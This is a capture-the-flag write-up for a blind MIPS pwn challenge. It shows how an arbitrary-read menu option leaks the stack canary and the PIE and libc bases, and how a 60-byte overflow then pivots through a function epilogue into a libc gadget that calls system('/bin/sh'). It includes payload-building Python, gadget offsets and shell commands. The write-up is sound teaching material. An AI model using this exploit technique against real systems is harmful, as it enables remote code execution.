# The Matrix

**Category:** Pwn · MIPS · **Points:** 500 · **Solves at capture:** 0 · **Flag:** `COMPFEST18{mY_G40t_5En!0r_kANnR!5h4_7HiNk_@_m!P5_PWN_w0UlD_b3_fUN_s0_I_cR3a7eD_iT_@Nd_m4K3_tH15_cH4lL_Bl1ND_t0_4Dd_s0M3_sP!cE5_d4774c83a556ee86}`

---

## Challenge Description

> Wake up, Neo...
> p.s. the shell is quiet, try `ls` to check if it actually works

No binary download. No libc attachment. Just a raw TCP port and a hint that the shell won't print a prompt. Everything you learn about the target has to come from the target itself.

---

## Initial Analysis

Connecting to the service reveals a menu-driven program running a MIPS32r2 big-endian binary under QEMU. The banner immediately leaks something interesting:

```
residual self image: 0x3ffff1a0
```

That address is not decoration — it is the exact stack address where the program will store our input when we pick option 2. We call this address **`L`** throughout.

The two menu options are:

| Option | What it does |
|--------|--------------|
| 1 | Reads a 4-byte-aligned address from us and prints the 4 bytes at that address as a hex word |
| 2 | Reads exactly 60 bytes (`0x3c`) from stdin starting at `L` |

Option 1 is an **arbitrary read primitive** with 4-byte alignment. Option 2 is a **stack buffer overflow** — the buffer is shorter than 60 bytes, so our write extends past the canary and over the saved frame pointer and return address.

The relevant frame layout relative to `L`:

```text
L + 0x00   start of our controlled input
L + 0x30   stack canary
L + 0x34   saved $fp
L + 0x38   saved $ra
```

Option 2 writes exactly through the saved return address — not one byte further. We control `$fp` and `$ra` but we cannot clobber anything that comes after.

**The challenge is entirely black-box.** There is no binary to download, so every offset, gadget address, and memory layout detail had to be discovered by using option 1 to walk through the process's own memory, one word at a time.

---

## The Vulnerability / Core Concept

### Two primitives that together break everything

**Arbitrary read (option 1)** lets us read any aligned word from the process address space. In one shot, this defeats:

- **Stack canary** — a random value the compiler inserts between a local buffer and saved registers. Before returning, the function checks the canary hasn't changed; if it has, the program crashes. Here we just read the canary with option 1 and write the exact same value back, so the check passes.
- **PIE ASLR** — position-independent executables are loaded at a random base each run. The stack holds a saved `$gp` (the MIPS global pointer register) that points into the executable image at a stable offset. We read it and subtract the known offset to get the base.
- **libc ASLR** — same idea. A saved return address from deep in the call stack points into libc at a known offset.

```python
main_base = scan(L - 0x2c) - 0x28010   # saved $gp -> PIE base
canary    = scan(L + 0x30)              # stack canary
libc_base = scan(L - 0x128) - 0x889c0  # saved libc code ptr -> libc base
```

**Stack overflow (option 2)** lets us redirect execution once we know all three values.

### MIPS calling convention and why it matters

MIPS passes the first argument to a function in `$a0` and typically loads the address being called into `$t9` before `jalr $t9`. This is different from x86-64 where a `call` instruction takes a direct address. We need gadgets that load both registers from memory before jumping.

The relevant libc gadget found by scanning libc's text segment:

```asm
lw    a0, 0x18(sp)   # 8fa40018 — load first argument from stack
beq   a1, a0, ...    # 10a40005
lw    t9, 0x24(sp)   # 8fb90024 — load function pointer from stack
jalr  t9             # 0320f809 — call it
nop                  # 00000000 (MIPS branch delay slot)
```

Located at `libc + 0x30dac`. If we point `$sp` at controlled memory before this gadget runs, we can make it call any function with any argument — specifically `system("/bin/sh")`.

`solve.py` reads and verifies these five instruction words before trusting the gadget address:

```python
expected = [0x8FA40018, 0x10A40005, 0x8FB90024, 0x0320F809, 0]
actual   = [scan(call_gadget + 4 * i) for i in range(5)]
if actual != expected:
    raise RuntimeError("unexpected libc; call gadget signature differs")
```

If the remote libc ever changes, the exploit refuses to proceed rather than silently jumping to garbage.

### Cache coherency is a MIPS reality (for shellcode approaches)

An alternative approach explored during the solve was staging raw MIPS shellcode into the buffer and jumping to it. On real MIPS hardware — and under strict QEMU emulation — the instruction cache and data cache are separate. Writing shellcode through the data path does not automatically invalidate the instruction cache, so the CPU might execute stale cached instructions instead of your new code. The `sc.S` / `write.S` / `write2.S` files in this repo are the shellcode stubs developed during that exploration. The final `solve.py` avoids this entirely by using only libc ROP, which lives in already-executable, already-cached memory.

---

## Exploitation

### Step 1 — Collect the leaks

On connection, parse the stack address from the banner. Then use option 1 three times:

```python
main_base = scan(L - 0x2c) - 0x28010
canary    = scan(L + 0x30)
libc_base = scan(L - 0x128) - 0x889c0
```

Derive the three useful addresses:

```python
pivot       = main_base + 0x0d1c   # main's function epilogue
call_gadget = libc_base + 0x30dac  # the lw a0/t9; jalr t9 gadget
system      = libc_base + 0x4eac8  # system()
```

### Step 2 — Stack pivot with the function epilogue

The goal is `system("/bin/sh")`, but the gadget expects specific values at `sp+0x18` and `sp+0x24`. After the overflow, `$sp` still points into the main frame — not into `L` where we have control.

We fix this by hijacking the function's own epilogue. The epilogue code at `main + 0x0d1c`:

```asm
move  sp, fp        # sp becomes whatever $fp holds
lw    ra, 0x74(sp)  # new ra loaded from the new sp
lw    fp, 0x70(sp)  # new fp loaded from the new sp
addiu sp, sp, 0x78  # advance sp by 0x78
jr    ra
nop
```

The trick: the epilogue sets `$sp = $fp`. If we control `$fp`, we control `$sp` on the next pass through the epilogue.

First overflow: set `$fp = L - 0x70` and `$ra = main + 0x0d1c` (the epilogue itself). The normal function return restores these and jumps back into the epilogue. On the second pass:

1. `sp = fp = L - 0x70`
2. `ra = [sp + 0x74] = [L + 4]` — the address we stored at offset 4 in our buffer
3. `fp = [sp + 0x70] = [L + 0]` — the value at offset 0 in our buffer
4. `sp += 0x78` — final `sp` lands at `L + 8`
5. jump to the call gadget

Now `sp` points into our buffer at `L + 8`. The gadget reads:

- `a0 = [sp + 0x18] = [L + 0x20]` — pointer to `"/bin/sh"` string
- `t9 = [sp + 0x24] = [L + 0x2c]` — `system`'s address
- `jalr t9` — calls `system("/bin/sh")`

### Step 3 — Assemble the payload

All 60 bytes, every field accounted for:

```text
offset  value              purpose
------  -----------------  ------------------------------------
0x00    0                  fp restored on second epilogue pass
0x04    libc + 0x30dac     ra restored on second pass -> call gadget
0x10    "/bin/sh\0"        the command string (8 bytes)
0x20    L + 0x10           pointer to "/bin/sh" -> loaded into a0
0x2c    libc + 0x4eac8     system() address -> loaded into t9
0x30    leaked canary      pass the canary check unchanged
0x34    L - 0x70           first saved fp -> pivot base for second epilogue
0x38    main + 0x0d1c      first saved ra -> jump back into epilogue
```

In Python (from `solve.py`):

```python
payload = bytearray(b"A" * 0x3c)
payload[0x00:0x04] = p32be(0)
payload[0x04:0x08] = p32be(call_gadget)
payload[0x10:0x18] = b"/bin/sh\x00"
payload[0x20:0x24] = p32be(L + 0x10)
payload[0x2c:0x30] = p32be(system)
payload[0x30:0x34] = p32be(canary)
payload[0x34:0x38] = p32be(L - 0x70)
payload[0x38:0x3c] = p32be(pivot)
```

The payload is sent as exactly 60 raw bytes with no trailing newline — sending 61 bytes would corrupt the overflow.

### Step 4 — Interact with the quiet shell

`system("/bin/sh")` spawns a shell but, as the challenge hint warns, it prints no `$` prompt. If you wait for a prompt, you'll wait forever and conclude the exploit failed. Instead, just send commands directly:

```python
time.sleep(0.4)
io.sendline(b"ls; cat /flag/flag.txt; echo __END__")
output = io.recvrepeat(5.0)
```

---

## Key Commands / Payloads

```bash
# Run the self-contained exploit (no pwntools required)
python3 solve.py

# Override the target host/port
HOST=REMOTE_HOST PORT=5000 python3 solve.py
```

To assemble the shellcode stubs (used during development):

```bash
mips-linux-gnu-as -o sc.o sc.S && mips-linux-gnu-objcopy -O binary sc.o sc.bin
```

The `exploit_staged.py` is an alternative approach using multiple re-entries into the read function (via `read_again = main + 0xc68`) and seven overlapping writes to build a longer ROP frame at `L + 0x100` before finally calling `system`. It demonstrates the staged-write technique in case the single-shot payload doesn't fit — this version depends on pwntools.

---

## Flag

```
COMPFEST18{mY_G40t_5En!0r_kANnR!5h4_7HiNk_@_m!P5_PWN_w0UlD_b3_fUN_s0_I_cR3a7eD_iT_@Nd_m4K3_tH15_cH4lL_Bl1ND_t0_4Dd_s0M3_sP!cE5_d4774c83a556ee86}
```

---

## Key Takeaways

**Arbitrary read is a force multiplier.** A single leak primitive that lets you read arbitrary memory simultaneously defeats the stack canary, PIE ASLR, and libc ASLR. Each protection on its own is meaningful; together they fall to one bug.

**Canaries only protect secrecy, not integrity.** If another bug exposes the canary value before you overflow, you can copy it back into the overflow verbatim. The check passes, the overflow still works. Here the arbitrary read was the exposure.

**Black-box reversing is feasible when the target leaks memory.** With no binary provided, option 1 was a remote memory viewer. Walking through text segments one word at a time reconstructed enough of the executable and libc to identify gadgets, verify their instruction bytes, and calculate every needed offset.

**MIPS epilogues make natural stack pivots.** The `move sp, fp` instruction at the top of a standard MIPS function epilogue hands you stack relocation for free — as long as you can plant a fake `$fp`. On x86-64 you usually need a dedicated `xchg esp, eax` or `leave` gadget; on MIPS the calling convention gives you one almost everywhere.

**MIPS instruction cache coherency matters for shellcode.** Writing shellcode into a data buffer and jumping to it on real MIPS (or strict emulation) requires an explicit cache flush (`cacheflush` / `syscall 4207`) before execution. The ROP approach sidesteps this entirely because libc code is already live in the instruction cache.

**A promptless shell is still a shell.** When the challenge says the shell is quiet, believe it. Send your commands speculatively, wait for output with a short timeout, and don't confuse silence with failure.
